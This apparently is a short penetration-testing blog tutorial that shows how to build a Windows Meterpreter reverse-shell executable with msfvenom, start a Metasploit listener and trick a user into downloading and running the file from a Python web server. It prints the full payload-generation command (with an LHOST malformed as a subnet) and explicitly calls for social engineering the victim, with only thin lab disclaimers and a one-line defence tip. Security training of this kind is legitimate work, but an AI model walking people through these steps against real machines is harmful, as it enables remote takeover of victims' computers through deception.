---
title: Windows Hacking
date: 2026-07-11
category: Security
summary: Setting up a reverse shell and metasploit listener for Windows penetration testing.
tags:
  - Metasploit
  - Windows
  - Reverse Shell
slug: windows-hacking
---

# Windows Hacking

WINDOWS AND LINUX HACKING

		
Create metasploit:

Before creating the metasploit, we need to figure out what is our Kali Linux local IP.
For that, run  “ip addr”  or  “ifconfig”

 
In the terminal run the follow command:

	msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.0.0/24 LPORT=4444 –f exe > reverse_shell.exe

 

The command above instructs msfvenom to generate a 32-bit Windows executable file that implements a reverse TCP connection for the payload. The format must be specified as being type .exe, and the local host (LHOST) and local port (LPORT) have to be defined. In our case, the LHOST is the IP address of our attacking Kali Linux machine that we got in the last command, and the LPORT is the port to listen on for a connection from the target once it has been compromised.
The name of the .exe is up to you. In this case I’ll be using reverse_shell.exe because our target will be a only for test purpose.

Connection:


We now need to set up a listener on the port we determined within the executable. We do this by launching Metasploit using the command msfconsole on the Kali Linux terminal.

 
The listener setup notes remain in text; the remote screenshots have been removed.


Review the listener options before running an authorized lab test.


Run only in a controlled environment.

 

Social Engineer:


Now it’s the part that you need to do some social engineer in order to make the user execute the program.
For this tutorial we will simply host the .exe on python3 and transfer it on the Windows Machine.

 
On the Windows machine you just need to access via the browser the IP/File.exe
The remote screenshots in this section have been removed.




 
Now execute and check the connection on the Kali Machine.


 

 

This lab exercise uses an isolated Windows endpoint.

How to Protect:
For this type of attacks the most important thing is to have the Firewall enabled. Windows Defender makes a good job protecting files like this.